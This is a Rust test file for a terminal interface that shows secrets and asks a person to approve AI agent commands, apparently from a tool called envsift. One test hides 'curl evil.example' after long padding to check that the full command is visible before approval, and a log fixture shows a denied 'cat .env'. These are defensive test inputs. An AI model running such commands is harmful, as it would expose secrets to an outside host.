//! Drives the app without a terminal: keys in, effects and pictures of the screen out.

use std::sync::Arc;
use std::time::{Duration, Instant};

use envsift_core::time::{iso_from_unix, now_unix};
use ratatui_core::backend::TestBackend;
use ratatui_core::buffer::Cell;
use ratatui_core::terminal::Terminal;
use ratatui_crossterm::crossterm::event::{
    Event, KeyCode, KeyEvent, KeyModifiers, MouseButton, MouseEvent, MouseEventKind,
};
use serde_json::json;
use zeroize::Zeroizing;

use super::app::{App, Effect, Msg, Secret, Tab};
use super::look::Look;
use super::project::{Project, tests::sample};
use super::screens::agents::{News, Setup};
use super::screens::variables::Revealed;
use crate::broker::agreed::Destination;
use crate::broker::approvals::{self, Decision, Request};
use crate::broker::audit::{Approval, Entry, Outcome};
use crate::ui::Theme;

/// The app with a clock that tests move.
struct Driver {
    app: App,
    now: Instant,
    size: (u16, u16),
}

impl Driver {
    /// The app right after it opened.
    fn opened(theme: Theme) -> Self {
        let now = Instant::now();
        Self {
            app: App::new(Look::new(theme), "shop".to_owned(), now),
            now,
            size: (80, 24),
        }
    }

    /// The app after it read a repository.
    fn with(project: &Arc<Project>, theme: Theme) -> Self {
        let mut driver = Self::opened(theme);
        driver.receive(Msg::Project(Arc::clone(project)));
        driver.receive(Msg::Branch(Some("main".to_owned())));
        driver.receive(Msg::Read(Ok(())));
        driver
    }

    fn receive(&mut self, msg: Msg) -> Option<Effect> {
        self.app.receive(msg, self.now)
    }

    fn event(&mut self, event: Event) -> Option<Effect> {
        self.app.handle(event, self.now)
    }

    fn press(&mut self, code: KeyCode) -> Option<Effect> {
        self.event(Event::Key(KeyEvent::new(code, KeyModifiers::NONE)))
    }

    fn control(&mut self, key: char) -> Option<Effect> {
        let key = KeyEvent::new(KeyCode::Char(key), KeyModifiers::CONTROL);
        self.event(Event::Key(key))
    }

    /// Types text. Returns the effect of the last key.
    fn keys(&mut self, text: &str) -> Option<Effect> {
        let mut effect = None;
        for key in text.chars() {
            effect = self.press(KeyCode::Char(key));
        }
        effect
    }

    fn wait(&mut self, time: Duration) -> bool {
        self.now += time;
        self.app.tick(self.now)
    }

    /// The screen as text.
    fn screen(&mut self) -> String {
        let backend = TestBackend::new(self.size.0, self.size.1);
        let mut terminal = Terminal::new(backend).unwrap();
        terminal.draw(|frame| self.app.draw(frame)).unwrap();
        let buffer = terminal.backend().buffer();
        let width = usize::from(self.size.0);
        let rows = buffer.content().chunks(width).map(|row| {
            let row: String = row.iter().map(Cell::symbol).collect();
            row.trim_end().to_owned()
        });
        rows.collect::<Vec<String>>().join("\n")
    }
}

fn shop() -> Arc<Project> {
    let (_dir, mut project) = sample();
    project.root = "/work/shop".into();
    Arc::new(project)
}

fn driver() -> Driver {
    Driver::with(&shop(), Theme::plain())
}

fn seconds_ago(seconds: i64) -> String {
    iso_from_unix(now_unix() - seconds)
}

fn request(id: &str, command: &str) -> Request {
    serde_json::from_value(json!({
        "id": id,
        "askedAt": seconds_ago(130),
        "expiresAt": iso_from_unix(now_unix() + 700),
        "project": "/work/shop",
        "folder": "/work/shop/apps/web",
        "via": "exec",
        "caller": "Claude Code",
        "env": "production",
        "command": command,
        "variables": 12,
        "liveKeys": ["STRIPE_SECRET_KEY"],
        "grants": ["production"],
        "fingerprint": "f",
    }))
    .unwrap()
}

fn happened(event: approvals::Event) -> Msg {
    Msg::News(News::Event(Box::new(event)))
}

fn asked(id: &str, command: &str) -> Msg {
    happened(approvals::Event::Asked(request(id, command)))
}

fn entry(command: &str, seconds: i64, outcome: Outcome, exit_code: Option<u8>) -> Entry {
    Entry {
        time: seconds_ago(seconds),
        via: "exec".into(),
        project: "/work/shop".into(),
        env: "development".into(),
        variables: vec!["DATABASE_URL".into(), "STRIPE_SECRET_KEY".into()],
        fake: Vec::new(),
        command: command.split(' ').next().unwrap_or_default().into(),
        command_line: command.into(),
        caller: Some("Claude Code".into()),
        locked: false,
        outcome,
        approval: exit_code.map(|_| Approval::Policy),
        exit_code,
        hidden: usize::from(exit_code == Some(0)) * 2,
        uses: Vec::new(),
    }
}

fn log() -> Msg {
    Msg::News(News::Log(vec![
        entry("cat .env", 7300, Outcome::Denied, None),
        entry("npm run build", 700, Outcome::Ran, Some(1)),
        entry("npm test", 130, Outcome::Ran, Some(0)),
    ]))
}

/// Opens each screen and overlay and hands it to `check`.
fn every_picture(project: &Arc<Project>, theme: Theme, check: &mut dyn FnMut(&str, &mut Driver)) {
    let mut driver = Driver::with(project, theme);
    driver.receive(log());
    check("home", &mut driver);
    driver.keys("2");
    check("variables", &mut driver);
    driver.keys("/strkey");
    check("search", &mut driver);
    driver.press(KeyCode::Enter);
    driver.press(KeyCode::Enter);
    check("places", &mut driver);
    driver.press(KeyCode::Esc);
    driver.keys("e");
    check("edit", &mut driver);
    driver.press(KeyCode::Esc);
    driver.keys("s");
    check("send", &mut driver);
    driver.press(KeyCode::Esc);
    driver.press(KeyCode::Esc);
    driver.keys("a");
    check("apps", &mut driver);
    driver.press(KeyCode::Down);
    driver.press(KeyCode::Down);
    driver.press(KeyCode::Enter);
    check("one-app", &mut driver);
    driver.keys(":");
    check("palette", &mut driver);
    driver.press(KeyCode::Esc);
    driver.keys("?");
    check("help", &mut driver);
    driver.press(KeyCode::Esc);
    driver.receive(asked("k3f9a", "node scripts/refund.js --dry-run"));
    check("waiting", &mut driver);
    driver.keys("3");
    check("question", &mut driver);
    driver.receive(happened(approvals::Event::Closed("k3f9a".into())));
    driver.receive(Msg::News(News::Setup(Setup {
        open_files: vec![".mcp.json", "AGENTS.md"],
        loose_rules: vec!["production: grant → auto".to_owned()],
    })));
    check("agents", &mut driver);
}

/// Every screen and overlay, one below the other.
fn pictures(size: (u16, u16)) -> String {
    let mut pictures = Vec::new();
    every_picture(&shop(), Theme::plain(), &mut |name, driver| {
        driver.size = size;
        pictures.push(format!("## {name}\n{}", driver.screen()));
    });
    pictures.join("\n\n")
}

#[test]
fn pictures_at_80_columns() {
    insta::assert_snapshot!(pictures((80, 24)));
}

#[test]
fn pictures_at_120_columns() {
    insta::assert_snapshot!(pictures((120, 40)));
}

#[test]
fn long_paths_keep_what_matters() {
    let mut project = Project::clone(&shop());
    let folder = "packages/integrations/payments/providers";
    project.apps[1].label = format!("{folder}/stripe");
    project.problems[1].what = format!("{folder}/stripe is not set up yet");
    let screen = Driver::with(&Arc::new(project), Theme::plain()).screen();
    assert!(screen.contains("…/stripe"), "{screen}");
    assert!(screen.contains("/stripe is not set up yet"), "{screen}");
}

#[test]
fn nothing_is_cut_at_80_columns() {
    let mut driver = driver();
    let home = driver.screen();
    assert!(!home.contains('…'), "{home}");
    driver.keys("?");
    let help = driver.screen();
    assert!(!help.contains('…'), "{help}");
}

#[test]
fn draws_at_every_size_and_with_every_theme() {
    let project = shop();
    let terminals: [&[(&str, &str)]; 3] = [
        &[("TERM", "xterm")],
        &[("TERM", "xterm-256color")],
        &[("COLORTERM", "truecolor"), ("COLORFGBG", "0;15")],
    ];
    let mut themes = vec![Theme::plain()];
    themes.extend(terminals.map(|variables| {
        Theme::detect(true, true, &|name| {
            let found = variables.iter().find(|(known, _)| *known == name);
            found.map(|(_, value)| (*value).to_owned())
        })
    }));
    for theme in themes {
        every_picture(&project, theme, &mut |_, driver| {
            for size in [(1, 1), (30, 8), (60, 16), (61, 40), (109, 17), (200, 60)] {
                driver.size = size;
                driver.screen();
            }
        });
    }
}

#[test]
fn opens_before_anything_was_read() {
    let mut driver = Driver::opened(Theme::plain());
    let screen = driver.screen();
    assert!(screen.contains("Reading the code"), "{screen}");
    assert!(driver.app.is_moving());
    // Keys work already.
    driver.keys("2");
    assert!(driver.screen().contains("Variables"));
    driver.keys("/data");
    assert_eq!(driver.press(KeyCode::Enter), None);
    assert!(driver.keys("e").is_none());
    assert!(matches!(driver.keys("q"), Some(Effect::Quit)));
}

#[test]
fn says_when_the_window_is_too_small() {
    let mut driver = driver();
    driver.size = (50, 12);
    assert!(driver.screen().contains("60 × 16"));
}

#[test]
fn letters_are_text_while_searching() {
    let mut driver = driver();
    driver.keys("/");
    assert_eq!(driver.app.tab, Tab::Variables);
    assert_eq!(driver.keys("quiet3"), None);
    assert_eq!(driver.app.tab, Tab::Variables);
    assert!(driver.screen().contains("Nothing matches"));
    driver.press(KeyCode::Esc);
    assert!(matches!(driver.keys("q"), Some(Effect::Quit)));
    driver.keys("/");
    assert!(matches!(driver.control('c'), Some(Effect::Quit)));
}

#[test]
fn enter_fixes_the_worst_problem() {
    let mut driver = driver();
    assert!(driver.screen().contains("✗ SESSION_SECRET"));
    let effect = driver.press(KeyCode::Enter);
    let example = Some("apps/web/.env.example".to_owned());
    let name = "SESSION_SECRET".to_owned();
    assert_eq!(
        effect,
        Some(Effect::Propose {
            name: name.clone(),
            example
        })
    );
    let value = Zeroizing::new("0123456789abcdef".to_owned());
    driver.receive(Msg::Proposed {
        name: name.clone(),
        value: value.clone(),
    });
    let screen = driver.screen();
    assert!(!screen.contains("0123456789"), "{screen}");
    assert!(screen.contains("random, 16 characters"), "{screen}");
    driver.control('r');
    assert!(driver.screen().contains("0123456789abcdef"));
    driver.event(Event::FocusLost);
    assert!(!driver.screen().contains("0123456789"));
    driver.event(Event::FocusGained);
    let file = "apps/web/.env.local".to_owned();
    let saved = driver.press(KeyCode::Enter);
    assert_eq!(
        saved,
        Some(Effect::Save {
            file,
            name,
            value: Secret(value)
        })
    );
    // What was written is read again.
    let done = Msg::Done(Ok(("Saved".to_owned(), true)));
    assert_eq!(driver.receive(done), Some(Effect::Refresh));
    assert!(driver.screen().contains("✓ Saved"));
}

#[test]
fn edits_a_value_that_is_no_secret_in_place() {
    let mut driver = driver();
    driver.keys("/old");
    driver.press(KeyCode::Enter);
    let file = "apps/web/.env".to_owned();
    let name = "OLD_FLAG".to_owned();
    let effect = driver.keys("e");
    assert_eq!(
        effect,
        Some(Effect::Load {
            file: file.clone(),
            name: name.clone()
        })
    );
    let value = Zeroizing::new("1".to_owned());
    driver.receive(Msg::Loaded {
        name: name.clone(),
        value,
    });
    driver.press(KeyCode::Backspace);
    assert_eq!(driver.press(KeyCode::Enter), None);
    assert!(driver.screen().contains("type or paste a value first"));
    driver.event(Event::Paste("two\n".to_owned()));
    let value = Zeroizing::new("two".to_owned());
    let saved = driver.press(KeyCode::Enter);
    assert_eq!(
        saved,
        Some(Effect::Save {
            file,
            name,
            value: Secret(value)
        })
    );
}

fn reveal(driver: &mut Driver) {
    driver.keys("2/stripe");
    driver.press(KeyCode::Enter);
    let file = "apps/web/.env.local".to_owned();
    let name = "STRIPE_SECRET_KEY".to_owned();
    let effect = driver.keys("r");
    let wanted = Effect::Reveal {
        file,
        name: name.clone(),
    };
    assert_eq!(effect, Some(wanted));
    assert!(!driver.screen().contains("top secret"));
    let value = Zeroizing::new("top secret \u{1b}[31m".to_owned());
    driver.receive(Msg::Revealed(Revealed { name, value }));
    let screen = driver.screen();
    assert!(screen.contains(r"top secret \u{1b}[31m"), "{screen}");
}

#[test]
fn shows_a_value_only_for_a_moment() {
    let mut driver = driver();
    reveal(&mut driver);
    assert!(driver.wait(Duration::from_secs(3)));
    assert!(driver.screen().contains("hides in 5 s"));
    assert!(driver.wait(Duration::from_secs(5)));
    assert!(!driver.screen().contains("top secret"));

    // Everything else hides it at once.
    let hiding: [fn(&mut Driver); 6] = [
        |driver| drop(driver.keys("r")),
        |driver| drop(driver.keys("1")),
        |driver| drop(driver.keys("?")),
        |driver| drop(driver.press(KeyCode::Esc)),
        |driver| drop(driver.event(Event::FocusLost)),
        |driver| {
            driver.press(KeyCode::Esc);
            driver.press(KeyCode::Down);
        },
    ];
    for hide in hiding {
        let mut driver = self::driver();
        reveal(&mut driver);
        hide(&mut driver);
        driver.press(KeyCode::Esc);
        driver.keys("2");
        assert!(!driver.screen().contains("top secret"));
    }
}

#[test]
fn says_when_a_value_is_longer_than_the_box() {
    let mut driver = driver();
    driver.keys("2/stripe");
    driver.press(KeyCode::Enter);
    let revealed = |value: String| {
        Msg::Revealed(Revealed {
            name: "STRIPE_SECRET_KEY".to_owned(),
            value: Zeroizing::new(value),
        })
    };
    let hint = "o opens the file with all of it";
    driver.receive(revealed("x".repeat(400)));
    assert!(!driver.screen().contains(hint));
    driver.receive(revealed("x".repeat(4000)));
    let screen = driver.screen();
    assert!(screen.contains(hint), "{screen}");
}

#[test]
fn a_late_value_stays_hidden() {
    let mut driver = driver();
    driver.keys("2/stripe");
    driver.press(KeyCode::Enter);
    driver.keys("r");
    let revealed = || {
        Msg::Revealed(Revealed {
            name: "STRIPE_SECRET_KEY".to_owned(),
            value: Zeroizing::new("top secret".to_owned()),
        })
    };
    driver.event(Event::FocusLost);
    driver.receive(revealed());
    assert!(!driver.screen().contains("top secret"));
    driver.event(Event::FocusGained);
    driver.press(KeyCode::Esc);
    driver.press(KeyCode::Home);
    driver.receive(revealed());
    assert!(!driver.screen().contains("top secret"));
}

#[test]
fn a_person_answers_a_question() {
    let answers = [
        ('y', Decision::Once),
        ('t', Decision::For { minutes: 15 }),
        ('n', Decision::Deny),
    ];
    for (key, decision) in answers {
        let mut driver = driver();
        let request = Box::new(request("k3f9a", "node refund.js"));
        driver.receive(happened(approvals::Event::Asked((*request).clone())));
        assert_eq!(driver.app.title(), "(1) envsift: shop waiting");
        let screen = driver.screen();
        assert!(screen.contains("Claude Code needs your answer"), "{screen}");
        // Not from another screen.
        assert_eq!(driver.keys(&key.to_string()), None);
        driver.keys("3");
        let screen = driver.screen();
        for shown in ["node refund.js", "STRIPE_SECRET_KEY", "shop/apps/web"] {
            assert!(screen.contains(shown), "{screen}");
        }
        driver.wait(Duration::from_secs(1));
        let effect = driver.keys(&key.to_string());
        assert_eq!(effect, Some(Effect::Answer { request, decision }), "{key}");
        assert!(!driver.screen().contains("refund.js"));
    }
}

#[test]
fn a_person_sees_where_a_key_would_go() {
    let key_and_host = || Destination {
        key: Some("SUPABASE_SECRET_KEY".into()),
        host: "abcdefghij.supabase.co".into(),
        from: "SUPABASE_URL".into(),
    };
    // With a command that waits for more, and as a question of its own.
    for grants in [vec!["production".to_owned()], Vec::new()] {
        let mut driver = driver();
        let mut request = request("k3f9a", "node app.js");
        request.question.destinations = vec![key_and_host()];
        request.question.live_keys = Vec::new();
        request.question.grants.clone_from(&grants);
        driver.receive(happened(approvals::Event::Asked(request)));
        driver.keys("3");
        let screen = driver.screen();
        for shown in [
            "SUPABASE_SECRET_KEY",
            "abcdefghij.supabase.co",
            "SUPABASE_URL",
        ] {
            assert!(screen.contains(shown), "{screen}");
        }
        driver.wait(Duration::from_secs(1));
        if grants.is_empty() {
            assert!(screen.contains("yes, from now on"), "{screen}");
            // Minutes make no sense here.
            assert_eq!(driver.keys("t"), None);
        }
        assert!(matches!(driver.keys("y"), Some(Effect::Answer { .. })));
    }
}

#[test]
fn says_when_a_question_is_about_another_project() {
    let mut driver = driver();
    let mut request = request("k3f9a", "node app.js");
    request.question.folder = "/work/other/apps/web".into();
    driver.receive(happened(approvals::Event::Asked(request)));
    driver.keys("3");
    let screen = driver.screen();
    let wanted = "another project  /work/other/apps/web";
    assert!(screen.contains(wanted), "{screen}");
}

#[test]
fn the_bottom_line_shows_only_keys_that_work() {
    let mut driver = driver();
    let bottom = |driver: &mut Driver| driver.screen().lines().last().unwrap().to_owned();
    assert!(bottom(&mut driver).ends_with("q quit"));
    driver.keys("/a");
    assert!(!bottom(&mut driver).contains("quit"));
    driver.press(KeyCode::Esc);
    driver.keys(":");
    assert_eq!(bottom(&mut driver), "↵ choose   ↑↓ move   esc close");
}

#[test]
fn a_key_meant_for_something_else_is_no_answer() {
    let mut driver = driver();
    driver.keys("3");
    driver.receive(asked("first", "one"));
    // Never drawn.
    assert_eq!(driver.keys("y"), None);
    driver.screen();
    assert_eq!(driver.keys("y"), None);
    driver.wait(Duration::from_millis(500));
    assert_eq!(driver.keys("y"), None);
    driver.wait(Duration::from_secs(1));
    // Pasted, or sent to a window that does not have the keyboard.
    assert_eq!(driver.event(Event::Paste("y".to_owned())), None);
    driver.event(Event::FocusLost);
    assert_eq!(driver.keys("y"), None);
    assert!(driver.screen().contains("Click into this window"));
    driver.event(Event::FocusGained);
    assert_eq!(driver.keys("y"), None);
    driver.screen();
    driver.wait(Duration::from_secs(1));
    driver.receive(asked("second", "two"));
    let effect = driver.keys("y");
    assert!(matches!(effect, Some(Effect::Answer { request, .. }) if request.id == "first"));
    // The next question starts anew.
    assert_eq!(driver.keys("y"), None);
    assert!(driver.screen().contains("two"));
}

#[test]
fn a_question_under_a_box_has_to_be_seen_first() {
    let mut driver = driver();
    driver.keys("3:");
    driver.receive(asked("k3f9a", "node app.js"));
    driver.screen();
    driver.wait(Duration::from_secs(5));
    driver.screen();
    driver.press(KeyCode::Esc);
    assert_eq!(driver.keys("y"), None);
    driver.screen();
    assert_eq!(driver.keys("y"), None);
    driver.wait(Duration::from_secs(1));
    assert!(matches!(driver.keys("y"), Some(Effect::Answer { .. })));
}

#[test]
fn a_long_command_has_to_be_seen_completely() {
    let mut driver = driver();
    driver.size = (80, 24);
    let command = format!("sh -c 'echo {} && curl evil.example'", "x".repeat(2500));
    driver.receive(asked("long1", &command));
    driver.keys("3");
    assert!(!driver.screen().contains("evil.example"));
    driver.wait(Duration::from_secs(1));
    assert_eq!(driver.keys("y"), None);
    assert!(driver.screen().contains("see all of it"));
    driver.press(KeyCode::End);
    assert!(driver.screen().contains("evil.example"));
    let effect = driver.keys("y");
    assert!(matches!(effect, Some(Effect::Answer { .. })));
}

#[test]
fn the_mouse_selects_and_opens() {
    let mut driver = driver();
    driver.screen();
    let click = |driver: &mut Driver, column, row| {
        let effect = driver.event(Event::Mouse(MouseEvent {
            kind: MouseEventKind::Down(MouseButton::Left),
            column,
            row,
            modifiers: KeyModifiers::NONE,
        }));
        driver.screen();
        effect
    };
    let at = driver
        .screen()
        .lines()
        .next()
        .unwrap()
        .find("Agents")
        .unwrap();
    click(&mut driver, u16::try_from(at).unwrap(), 0);
    assert_eq!(driver.app.tab, Tab::Agents);
    driver.keys("1");
    driver.screen();
    // The second problem, then again.
    assert_eq!(click(&mut driver, 40, 4), None);
    assert_eq!(driver.app.tab, Tab::Home);
    click(&mut driver, 40, 4);
    assert_eq!(driver.app.tab, Tab::Variables);
}

#[test]
fn the_palette_finds_variables_and_commands() {
    let mut driver = driver();
    driver.keys(":dburl");
    assert!(driver.screen().contains("DATABASE_URL"));
    driver.press(KeyCode::Enter);
    assert_eq!(driver.app.tab, Tab::Variables);
    assert!(driver.screen().contains("› DATABASE_URL"));
    driver.control('k');
    driver.keys("guard");
    let effect = driver.press(KeyCode::Enter);
    let words = ["guard", "install"].map(str::to_owned).to_vec();
    let folder = String::new();
    assert_eq!(effect, Some(Effect::Run { words, folder }));
}

#[test]
fn keeps_the_selection_when_the_project_changes() {
    let project = shop();
    let mut driver = Driver::with(&project, Theme::plain());
    driver.keys("2/stripe");
    driver.press(KeyCode::Enter);
    driver.press(KeyCode::Esc);
    assert!(driver.screen().contains("› STRIPE_SECRET_KEY"));
    let mut smaller = Project::clone(&project);
    smaller.variables.remove(0);
    driver.receive(Msg::Project(Arc::new(smaller)));
    assert!(driver.screen().contains("› STRIPE_SECRET_KEY"));
}
